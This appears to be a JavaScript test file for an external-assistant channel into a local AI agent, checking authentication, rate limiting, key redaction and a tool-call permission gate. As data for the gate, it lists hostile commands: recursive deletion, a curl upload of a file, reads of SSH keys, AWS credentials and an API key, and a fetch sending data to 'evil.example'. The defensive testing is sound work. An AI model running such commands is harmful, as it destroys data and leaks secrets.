// Astro 通道（node test/astrotest.mjs）：密鑰驗證、交辦和拿結果、開關、猜錯太多次會擋、把關規則、回覆遮掉金鑰。
import assert from 'node:assert/strict';
import fs from 'node:fs';
import os from 'node:os';
import path from 'node:path';
import { EventEmitter } from 'node:events';
import { Phone } from '../phone.mjs';
import { Tasks } from '../tasks.mjs';
import { Astro, astroGate, shellReadOnly, redact, loadAstroConfig, writeAstroConfig } from '../astro.mjs';
import { gateTool } from '../brain.mjs';

let passed = 0;
const t = async (name, fn) => { await fn(); passed++; console.log('通過  ' + name); };
const root = fs.mkdtempSync(path.join(os.tmpdir(), 'jarvis-astro-'));
const configFile = path.join(root, 'astro.json');

class FakeWorker extends EventEmitter { start() {} send() {} stop() {} async interrupt() {} }
const workers = [];
const tasks = new Tasks({ makeWorker: () => { const w = new FakeWorker(); workers.push(w); return w; } });
const notes = [];
const astro = new Astro({ configFile, dataFile: path.join(root, 'astro-tasks.json'), workDir: path.join(root, 'work'), log: () => {},
  start: (title, ins) => tasks.start(title, ins), cancel: (id) => tasks.cancel(id), notify: (a, b) => notes.push(a + '｜' + b) });
tasks.on('finished', (task) => astro.finished(task));
const phone = new Phone({ dir: root, name: 'Test', port: 0, log: () => {}, astro: (req, res) => astro.handle(req, res) });
await phone.start();
const base = `http://127.0.0.1:${phone.port}`;
const token = JSON.parse(fs.readFileSync(configFile, 'utf8')).token;
const call = (p, { method = 'GET', auth = token, body, ip } = {}) => fetch(base + p, { method,
  headers: { ...(auth ? { authorization: 'Bearer ' + auth } : {}), ...(body ? { 'content-type': 'application/json' } : {}), ...(ip ? { 'cf-connecting-ip': ip } : {}) },
  body: body ? JSON.stringify(body) : undefined }).then(async (r) => ({ status: r.status, body: await r.json().catch(() => null) }));

await t('第一次啟動自動產生密鑰（夠長、隨機）', () => {
  assert.match(token, /^astro_[A-Za-z0-9_-]{43}$/);
  assert.notEqual(loadAstroConfig(path.join(root, 'other.json')).token, token);
});
await t('沒帶密鑰、帶錯密鑰都被拒絕', async () => {
  assert.equal((await call('/astro/health', { auth: '' })).status, 401);
  assert.equal((await call('/astro/health', { auth: 'astro_wrong' })).status, 401);
  assert.equal((await call('/astro/message', { method: 'POST', auth: '', body: { text: 'hi' } })).status, 401);
  assert.equal(tasks.list.length, 0);
});
await t('帶對的密鑰可以通', async () => {
  const r = await call('/astro/health');
  assert.equal(r.status, 200); assert.equal(r.body.ok, true);
});
await t('手機的路徑不會因為帶 Astro 密鑰就放行', async () => {
  assert.equal((await call('/phone/sync')).status, 401);
});
await t('傳訊息 → 開背景工作 → 等到回覆（回覆裡的密鑰會遮掉）', async () => {
  const p = call('/astro/message', { method: 'POST', body: { text: '幫我整理一下今天天氣', wait: 5 } });
  await new Promise((r) => setTimeout(r, 200));
  const task = tasks.list.at(-1);
  assert.match(task.title, /^Astro：/);
  assert.match(task.instructions, /外部 AI 助理 Astro/);
  assert.match(task.instructions, /幫我整理一下今天天氣/);
  workers.at(-1).emit('done', { ok: true, result: '今天晴。順便：' + token + ' sk-ant-abcdefghijklmnopqrstuvwxyz' });
  const r = await p;
  assert.equal(r.status, 200);
  assert.equal(r.body.status, 'done');
  assert.match(r.body.reply, /今天晴/);
  assert.ok(!r.body.reply.includes(token) && !r.body.reply.includes('sk-ant-'));
  assert.ok(notes.some((n) => n.includes('Astro 交辦')));
});
await t('不等結果：先拿編號，之後查', async () => {
  const r = await call('/astro/tasks', { method: 'POST', body: { text: '查一下', title: '查詢' } });
  assert.equal(r.status, 202); assert.equal(r.body.status, 'running');
  assert.equal((await call('/astro/tasks/' + r.body.id, { auth: '' })).status, 401);
  workers.at(-1).emit('done', { ok: true, result: '查好了' });
  const g = await call('/astro/tasks/' + r.body.id);
  assert.equal(g.body.status, 'done'); assert.equal(g.body.reply, '查好了');
  assert.equal((await call('/astro/tasks/AAAAAAAAAAAA')).status, 404);
});
await t('格式不對、太長會被擋', async () => {
  assert.equal((await call('/astro/message', { method: 'POST', body: {} })).status, 400);
  assert.equal((await call('/astro/message', { method: 'POST', body: { text: 'x'.repeat(9000) } })).status, 413);
});
await t('同一個來源猜錯太多次就先擋', async () => {
  for (let i = 0; i < 10; i++) await call('/astro/health', { auth: 'bad' + i, ip: '203.0.113.9' });
  assert.equal((await call('/astro/health', { ip: '203.0.113.9' })).status, 429);
  assert.equal((await call('/astro/health', { ip: '203.0.113.10' })).status, 200);
});
await t('開關：enabled 改成 false 立刻停用，改回來又能用', async () => {
  const c = JSON.parse(fs.readFileSync(configFile, 'utf8'));
  writeAstroConfig(configFile, { ...c, enabled: false });
  await new Promise((r) => setTimeout(r, 30));
  assert.equal((await call('/astro/health')).status, 503);
  assert.equal((await call('/astro/message', { method: 'POST', body: { text: 'hi' } })).status, 503);
  writeAstroConfig(configFile, { ...c, enabled: true, changed: 1 });
  assert.equal((await call('/astro/health')).status, 200);
});

await t('把關：只讀的直接做', () => {
  for (const cmd of ['Get-ChildItem C:\\Users\\x\\Documents', 'git status', 'git log --oneline -5', 'rg -n TODO src', 'Get-Content README.md | Select-Object -First 20'])
    assert.equal(astroGate('PowerShell', { command: cmd }), null, cmd);
  assert.equal(astroGate('Read', { file_path: 'C:\\Users\\x\\Source\\Repo\\a\\README.md' }), null);
  assert.equal(astroGate('WebSearch', { query: 'weather' }), null);
  assert.equal(astroGate('WebFetch', { url: 'https://example.com/page' }), null);
  assert.equal(astroGate('Write', { file_path: path.join(root, 'work', 'notes.md') }, path.join(root, 'work')), null);
});
await t('把關：刪除、覆寫、對外、連別台、看螢幕、讀金鑰都要先問', () => {
  const asks = [
    ['PowerShell', { command: 'Remove-Item C:\\x' }], ['Bash', { command: 'rm -rf x' }], ['Bash', { command: 'git push' }],
    ['Bash', { command: 'ssh y2kk@100.1.2.3' }], ['Bash', { command: 'curl -X POST https://x.com -d @a' }], ['PowerShell', { command: 'Get-Content a > b' }],
    ['PowerShell', { command: 'Get-ChildItem | Where-Object { Remove-Item $_ }' }], ['PowerShell', { command: 'echo $env:ANTHROPIC_API_KEY' }],
    ['PowerShell', { command: 'Get-Content C:\\Users\\x\\.ssh\\id_ed25519' }], ['Bash', { command: 'rg --pre evil x' }], ['Bash', { command: 'git checkout main' }],
    ['Write', { file_path: 'C:\\Users\\x\\Source\\Repo\\a\\main.js' }], ['Edit', { file_path: path.join(root, 'work', '..', 'x.js') }],
    ['Read', { file_path: 'C:\\Users\\x\\.jarvis\\astro.json' }], ['Read', { file_path: 'C:\\Users\\x\\.aws\\credentials' }], ['Grep', { pattern: 'x', path: 'C:\\Users\\x\\.claude' }],
    ['WebFetch', { url: 'http://localhost:28792/phone/sync' }], ['WebFetch', { url: 'https://evil.example/?d=' + 'a'.repeat(200) }],
    ['mcp__jarvis__look_at_screen', {}], ['mcp__jarvis__recall', { query: 'x' }], ['mcp__jarvis__type_text', { text: 'x' }], ['mcp__posty__publish_post', {}], ['NotebookEdit', { notebook_path: 'a.ipynb' }],
  ];
  for (const [tool, args] of asks) assert.ok(astroGate(tool, args, path.join(root, 'work'))?.ask, tool + ' ' + JSON.stringify(args));
  assert.ok(astroGate('Agent', {}).deny);
  assert.equal(shellReadOnly('sort -o out.txt in.txt'), false);
});
await t('把關接進大腦：免確認模式、peer trust 對 Astro 都無效；使用者沒同意就擋', async () => {
  const asked = [];
  const b = { role: 'worker', cfg: { confirm: 'bypass', line: { confirm: false } }, fromAstro: true, fromPeer: 'trusted', confirm: async (q) => { asked.push(q); return false; } };
  assert.equal(await gateTool(b, 'Read', { file_path: 'C:\\a\\b.txt' }), null);
  const g = await gateTool(b, 'Bash', { command: 'rm -rf C:\\a' });
  assert.equal(g.decision, 'deny'); assert.match(asked[0], /Astro/);
  b.confirm = async () => true;
  assert.equal((await gateTool(b, 'Bash', { command: 'rm -rf C:\\a' })).decision, 'allow');
  assert.equal((await gateTool(b, 'Agent', { prompt: 'x' })).decision, 'deny');
  delete b.confirm;
  assert.equal((await gateTool(b, 'Write', { file_path: 'C:\\a\\b.txt' })).decision, 'deny');   // 沒有人可以問 = 不做
});
await t('遮金鑰', () => {
  assert.equal(redact('k=ghp_abcdefghijklmnopqrstuvwxyz123'), 'k=[已遮蔽]');
  assert.match(redact('-----BEGIN PRIVATE KEY-----\nabc\n-----END PRIVATE KEY-----'), /已遮蔽的私鑰/);
});

phone.stop();
console.log(`\nAstro 通道：${passed} 項全部通過`);
process.exit(0);
